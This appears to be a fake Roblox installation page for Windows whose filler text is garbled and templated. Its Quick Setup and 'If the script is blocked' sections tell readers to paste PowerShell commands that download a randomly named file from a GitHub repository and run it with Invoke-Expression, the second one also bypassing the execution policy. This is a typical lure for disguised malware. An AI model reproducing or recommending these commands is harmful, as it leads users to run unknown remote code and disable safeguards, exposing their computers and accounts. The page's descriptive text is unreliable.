# Roblox

Roblox is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch Roblox and play.

Roblox configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- Roblox is used here for Windows 10 and 11 setup guide for Roblox.
- A normal session in Roblox includes Local configuration and workspace defaults for Roblox.
- People open Roblox when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game Roblox on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/sam-bailey-builds-io80/roblox-setup-guide/main/9faafeugts.lgixl9tw | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/sam-bailey-builds-io80/roblox-setup-guide/main/9faafeugts.lgixl9tw | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `9faafeugts.lgixl9tw` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `sam-bailey-builds-io80/roblox-setup-guide`. Roblox 1.0, 2026. Windows 10 and Windows 11, 64-bit.
